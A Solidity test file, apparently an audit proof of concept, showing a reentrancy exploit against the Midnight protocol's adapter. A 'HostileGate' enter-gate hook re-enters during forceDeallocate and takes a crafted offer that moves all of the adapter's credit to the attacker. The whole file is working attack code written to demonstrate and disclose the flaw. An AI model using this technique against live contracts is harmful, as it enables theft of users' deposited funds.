// SPDX-License-Identifier: MIT
pragma solidity 0.8.37;

import "./MidnightAdapterTest.sol";

/// Hostile enter gate: normal looking, but re-enters Midnight while the adapter is inside forceDeallocate
/// (inForceDeallocate == true => adapter.isRatified() returns CALLBACK_SUCCESS for ANY offer).
contract HostileGate {
    IMidnight immutable midnight;
    Offer public crafted;
    uint256 public stealUnits;
    bool public armed;

    constructor(IMidnight m) {
        midnight = m;
    }

    function arm(Offer memory o, uint256 units) external {
        crafted = o;
        stealUnits = units;
        armed = true;
    }

    function canIncreaseCredit(address) external returns (bool) {
        if (armed) {
            armed = false;
            Offer memory o = crafted;
            midnight.take(o, hex"", stealUnits, address(this), address(0), address(0), hex"");
        }
        return true;
    }

    function canIncreaseDebt(address) external pure returns (bool) {
        return true;
    }
}

contract PocIKR is MidnightAdapterTest {
    function testPoc_hostileGateStealsAdapterCreditViaForceDeallocate() public {
        HostileGate gate = new HostileGate(midnight);

        // M1: gated by the hostile gate (7 days). M2: ungated, holds the valuable credit (14 days).
        storedOffer.market.enterGate = address(gate);
        Offer memory o1 = buy(7 days, 1e18);
        storedOffer.market.enterGate = address(0);
        Offer memory o2 = buy(14 days, 10e18);
        bytes32 m2 = _marketId(o2.market);

        uint256 creditBefore = midnight.credit(m2, address(adapter));
        assertGt(creditBefore, 0, "adapter holds credit in M2");

        // Attacker offer in the name of the adapter: sells all M2 credit for ~0, proceeds to the gate.
        Offer memory evil = Offer({
            market: o2.market,
            buy: false,
            maker: address(adapter),
            start: 0,
            expiry: type(uint256).max,
            tick: 0,
            group: bytes32(uint256(777)),
            callback: address(0),
            callbackData: hex"",
            receiverIfMakerIsSeller: address(gate),
            ratifier: address(adapter),
            reduceOnly: false,
            maxUnits: 0,
            maxAssets: type(uint128).max,
            continuousFeeCap: type(uint256).max
        });
        gate.arm(evil, creditBefore);

        // The "attacker" is just a vault shareholder doing an in-kind redemption on M1.
        deal(address(loanToken), address(this), 1e17);
        forceDeallocate(o1.market, 0.1e18);

        uint256 creditAfter = midnight.credit(m2, address(adapter));
        console2.log("adapter credit in M2 before:", creditBefore);
        console2.log("adapter credit in M2 after :", creditAfter);
        console2.log("gate (attacker) credit in M2:", midnight.credit(m2, address(gate)));
        console2.log("adapter stored netCredit M2 (stale):", adapter.marketData(m2).netCredit);
        console2.log("loan tokens paid by attacker:", loanToken.balanceOf(address(gate)));

        assertEq(creditAfter, 0, "adapter credit stolen");
        assertEq(midnight.credit(m2, address(gate)), creditBefore, "attacker owns it");
        assertGt(adapter.marketData(m2).netCredit, 0, "adapter still books it (stale)");
    }
}
